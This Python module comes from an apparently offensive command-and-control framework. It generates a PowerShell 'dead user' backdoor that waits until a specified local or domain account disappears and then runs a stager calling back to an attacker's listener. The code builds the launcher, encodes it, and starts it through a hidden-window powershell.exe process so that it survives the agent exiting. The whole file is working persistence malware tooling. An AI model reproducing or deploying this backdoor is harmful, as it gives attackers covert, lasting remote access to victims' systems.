from simaptic.server.common import helpers
from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult
from simaptic.server.utils.module_util import write_module_outfile
from simaptic.server.utils.option_util import coerce_legacy_value


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        script = """
function Invoke-DeadUserBackdoor
{
    Param(
    [Parameter(Mandatory=$False,Position=1)]
    [int]$Timeout=0,
    [Parameter(Mandatory=$False,Position=2)]
    [int] $Sleep=30,
    [Parameter(Mandatory=$True,Position=3)]
    [string] $Username,
    [Parameter(Mandatory=$False,Position=4)]
    [switch] $Domain
    )

    $running=$True
    $match =""
    $starttime = Get-Date
    while($running)
    {
        if ($Timeout -ne 0 -and ($([DateTime]::Now) -gt $starttime.addseconds($Timeout)))
        {
            $running=$False
        }
        if($Domain)
        {
            $UserSearcher = [adsisearcher]"(&(samAccountType=805306368)(samAccountName=*$UserName*))"
            $UserSearcher.PageSize = 1000
            $count = @($UserSearcher.FindAll()).Count
            if($count -eq 0)
            {
                Write-Verbose "Domain user $Username not found!"
                $match=$True
            }
        }
        else
        {
            $comp = $env:computername
            [ADSI]$server="WinNT://$comp"
            $usercheck = $server.children | where{$_.schemaclassname -eq "user" -and $_.name -eq $Username}
            if(-not $usercheck)
            {
                $match=$True
            }
        }
        if($match)
        {
            REPLACE_LAUNCHER
            $running=$False
        }
        else
        {
            Start-Sleep -s $Sleep
        }
    }
}
Invoke-DeadUserBackdoor"""

        listener_name = params["Listener"]

        if not context.main_menu.listenersv2.get_active_listener_by_name(listener_name):
            # not a valid listener, return nothing for the script
            raise ModuleValidationException("Invalid listener: " + listener_name)

        # build the (unencoded) launcher for the listener
        stager_code = context.main_menu.stagergenv2.generate_launcher(
            listener_name, language="powershell", encode=False
        )

        if not stager_code:
            raise ModuleValidationException("Error creating stager")

        script = script.replace("REPLACE_LAUNCHER", stager_code)

        for option, raw_value in params.items():
            values = coerce_legacy_value(raw_value)
            if (
                (
                    option.lower() != "agent"
                    and option.lower() != "listener"
                    and option.lower() != "outfile"
                )
                and values
                and values != ""
            ):
                if isinstance(raw_value, bool):
                    # Native boolean -> [switch]: bare flag only when set,
                    # never "-Option False".
                    if raw_value:
                        script += " -" + str(option)
                else:
                    script += " -" + str(option) + " " + str(values)

        out_file = params["OutFile"]
        if out_file != "":
            out_path = write_module_outfile(out_file, script)
            raise ModuleValidationException(
                f"[+] PowerBreach deaduser backdoor written to {out_path}"
            )

        # transform the backdoor into something launched by powershell.exe
        # so it survives the agent exiting
        modifiable_launcher = "powershell.exe -noP -sta -w 1 -enc "
        launcher = helpers.powershell_launcher(script, modifiable_launcher)
        stager_code = "C:\\Windows\\System32\\WindowsPowershell\\v1.0\\" + launcher
        parts = stager_code.split(" ")

        # set up the start-process command so no new windows appears
        script = "Start-Process -NoNewWindow -FilePath '{}' -ArgumentList '{}'; 'PowerBreach Invoke-DeadUserBackdoor started'".format(
            parts[0], " ".join(parts[1:])
        )

        return context.finish_inline(script)
